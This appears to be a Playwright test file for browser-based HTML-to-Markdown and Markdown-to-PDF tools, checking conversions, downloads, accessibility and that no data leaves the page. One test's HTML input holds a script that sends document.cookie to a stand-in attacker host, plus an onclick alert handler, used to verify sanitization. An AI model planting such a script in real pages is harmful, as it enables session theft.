import { expect, test, type Page } from '@playwright/test'
import { readFile } from 'node:fs/promises'
import { pdfText, watch } from './pdfedit-helpers'

const open = (page: Page, id: string) => page.goto(`/tools/${id}`)
const exact = (page: Page, label: string) => page.getByLabel(label, { exact: true })

const noHorizontalScroll = (page: Page) =>
  page.evaluate(() => document.documentElement.scrollWidth <= document.documentElement.clientWidth)

test('html to markdown: converts, warns about what is lost, downloads the same text, sends nothing', async ({
  page,
}) => {
  const w = watch(page)
  await open(page, 'html-to-markdown')
  await expect(page.getByTestId('local-note')).toContainText('Runs in your browser')
  await exact(page, 'HTML').fill(
    '<script>fetch("https://evil.example/?x="+document.cookie)</script><h1>Plan</h1><p>See <a href="https://example.com/a">this</a> and <strong>that</strong> <u>u</u></p><img src="https://tracker.example/p.gif" alt="pic"><table><thead><tr><th>A</th><th>B</th></tr></thead><tbody><tr><td>1</td><td>2</td></tr></tbody></table><p onclick="alert(1)">x</p>',
  )
  const out = exact(page, 'Markdown')
  await expect(out).toHaveValue(
    /^# Plan\n\nSee \[this\]\(https:\/\/example\.com\/a\) and \*\*that\*\* u\n/,
  )
  await expect(out).toHaveValue(/\| A \| B \|\n\| --- \| --- \|\n\| 1 \| 2 \|/)
  await expect(out).toHaveValue(/!\[pic\]\(https:\/\/tracker\.example\/p\.gif\)/)
  const notes = page.locator('ul.border-amber-600')
  await expect(notes).toContainText('Removed for safety')
  await expect(notes).toContainText('Underline')
  await expect(notes).toContainText('image')
  const shown = await out.inputValue()
  const [dl] = await Promise.all([
    page.waitForEvent('download'),
    page.getByRole('button', { name: 'Download converted.md' }).click(),
  ])
  expect((await readFile((await dl.path()) as string)).toString('utf8')).toBe(shown)
  // options change the output
  await exact(page, 'Bullets').selectOption({ label: '* star' })
  await exact(page, 'HTML').fill('<ul><li>a</li><li>b</li></ul>')
  await expect(out).toHaveValue('* a\n* b\n')
  await exact(page, 'HTML').fill('x'.repeat(10) + '<p>é</p>')
  await expect(out).toHaveValue('xxxxxxxxxx\n\né\n')
  expect(await noHorizontalScroll(page)).toBe(true)
  w.expectClean()
})

test('html to markdown: keyboard only, can load an .html file', async ({ page }) => {
  await open(page, 'html-to-markdown')
  await page.locator('input[type=file]').setInputFiles({
    name: 'a.html',
    mimeType: 'text/html',
    buffer: Buffer.from('<h2>From file</h2><ul><li>one</li></ul>'),
  })
  await expect(exact(page, 'Markdown')).toHaveValue('## From file\n\n- one\n')
  await exact(page, 'HTML').focus()
  await page.keyboard.press('Tab')
  await expect(page.locator('input[type=file]')).toBeFocused()
  await page.keyboard.press('Tab')
  await expect(exact(page, 'Headings')).toBeFocused()
})

test('markdown to pdf: makes a text PDF, the download is decoded and checked, nothing is sent', async ({
  page,
}) => {
  const w = watch(page)
  await open(page, 'markdown-to-pdf')
  await expect(page.getByTestId('local-note')).toContainText('Runs in your browser')
  await exact(page, 'Markdown').fill(
    '# Hello Привет\n\nA paragraph with **bold** and a [link](https://example.com/x).\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n![img](x.png)\n',
  )
  await page.getByRole('button', { name: 'Make PDF' }).click()
  const res = page.getByTestId('md-result')
  await expect(res).toContainText('Done. 1 page')
  await expect(res).toContainText('image not supported')
  const [dl] = await Promise.all([
    page.waitForEvent('download'),
    res.getByRole('button', { name: /Download document\.pdf/ }).click(),
  ])
  const bytes = new Uint8Array(await readFile((await dl.path()) as string))
  expect(new TextDecoder().decode(bytes.slice(0, 5))).toBe('%PDF-')
  const text = (await pdfText(bytes)).join(' ').replace(/\s+/g, ' ')
  expect(text).toContain('Hello Привет')
  expect(text).toContain('link (https://example.com/x)')
  expect(text).toContain('[Image: img]')
  const { PDFDocument } = await import('@cantoo/pdf-lib')
  const doc = await PDFDocument.load(bytes)
  expect(doc.getPageCount()).toBe(1)
  expect(doc.getPage(0).getSize().width).toBeCloseTo(595.28, 1)
  w.expectClean()
})

test('markdown to pdf: options change the page, an unsupported character is named, long text pages', async ({
  page,
}) => {
  await open(page, 'markdown-to-pdf')
  await exact(page, 'Page size').selectOption({ label: 'US Letter' })
  await exact(page, 'Markdown').fill(
    Array.from({ length: 120 }, (_, i) => `Paragraph ${i} with some words in it.`).join('\n\n'),
  )
  await page.getByRole('button', { name: 'Make PDF' }).click()
  const res = page.getByTestId('md-result')
  await expect(res).toContainText(/Done\. \d+ pages/)
  const [dl] = await Promise.all([
    page.waitForEvent('download'),
    res.getByRole('button', { name: /Download document\.pdf/ }).click(),
  ])
  const bytes = new Uint8Array(await readFile((await dl.path()) as string))
  const { PDFDocument } = await import('@cantoo/pdf-lib')
  const doc = await PDFDocument.load(bytes)
  expect(doc.getPageCount()).toBeGreaterThan(2)
  expect(doc.getPage(0).getSize()).toEqual({ width: 612, height: 792 })
  const pages = await pdfText(bytes)
  expect(pages[0]).toContain('Paragraph 0')
  expect(pages[pages.length - 1]).toContain('Paragraph 119')

  await exact(page, 'Markdown').fill('Fine text then 日本語 here')
  await expect(res).toHaveCount(0)
  await page.getByRole('button', { name: 'Make PDF' }).click()
  const alert = page.getByRole('alert').filter({ hasText: 'U+65E5' })
  await expect(alert).toContainText('cannot be written')
  expect(await noHorizontalScroll(page)).toBe(true)
})

test('markdown to pdf: keyboard operation and a 360 px wide screen', async ({ page }) => {
  await page.setViewportSize({ width: 360, height: 740 })
  await open(page, 'markdown-to-pdf')
  await exact(page, 'Markdown').fill('# Keys\n\ntext')
  await page.getByRole('button', { name: 'Make PDF' }).focus()
  await page.keyboard.press('Enter')
  await expect(page.getByTestId('md-result')).toContainText('Done.')
  expect(await noHorizontalScroll(page)).toBe(true)
  await open(page, 'html-to-markdown')
  expect(await noHorizontalScroll(page)).toBe(true)
})
